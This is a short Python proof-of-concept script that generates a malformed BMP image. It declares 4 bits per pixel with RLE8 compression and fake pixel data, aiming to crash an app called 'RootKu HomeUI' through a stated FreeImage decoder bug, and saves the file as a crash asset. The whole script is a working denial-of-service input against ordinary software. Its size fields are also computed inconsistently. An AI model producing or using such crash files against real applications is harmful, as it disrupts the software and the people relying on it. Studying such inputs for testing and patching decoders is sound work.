#!/usr/bin/env python3
"""
Generate malformed BMP for RootKu HomeUI crash.
63x3 pixels, header declares 4bpp but uses RLE8 compression.
This inconsistent combination triggers FreeImage decoder bug.
"""
import struct

# BMP header (14 bytes)
# 'BM', file size, reserved, offset to pixel data
file_size = 14 + 40 + 63 * 3  # header + info + pixel data (approx)
offset = 14 + 40  # after headers

# DIB header (40 bytes) - BITMAPINFOHEADER
width = 63
height = 3
bpp = 4  # declares 4 bits per pixel
compression = 1  # BI_RLE8 (but we'll write raw data to confuse it)

# Pixel data (malformed - not proper RLE8)
# Just write some bytes that look like RLE8 but aren't
pixel_data = b'\x00\x00' * 100  # fake RLE8 data

# Build BMP
bmp = b'BM'
bmp += struct.pack('<I', len(bmp) + 40 + len(pixel_data))  # file size
bmp += struct.pack('<HH', 0, 0)  # reserved
bmp += struct.pack('<I', offset)  # pixel data offset

# DIB header
bmp += struct.pack('<I', 40)  # header size
bmp += struct.pack('<i', width)  # width
bmp += struct.pack('<i', height)  # height
bmp += struct.pack('<HH', 1, bpp)  # planes, bits per pixel
bmp += struct.pack('<I', compression)  # compression (RLE8)
bmp += struct.pack('<I', len(pixel_data))  # image size
bmp += struct.pack('<ii', 0, 0)  # x/y pixels per meter
bmp += struct.pack('<I', 0)  # colors used
bmp += struct.pack('<I', 0)  # important colors

# Pixel data
bmp += pixel_data

import os
out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "assets", "HomeUIcrash.bmp")
os.makedirs(os.path.dirname(out), exist_ok=True)
with open(out, 'wb') as f:
    f.write(bmp)

print(f"Created malformed BMP: {len(bmp)} bytes")
print(f"  Width: {width}, Height: {height}")
print(f"  Declared bpp: {bpp}, Compression: {compression} (RLE8)")
print(f"  Pixel data: {len(pixel_data)} bytes (malformed)")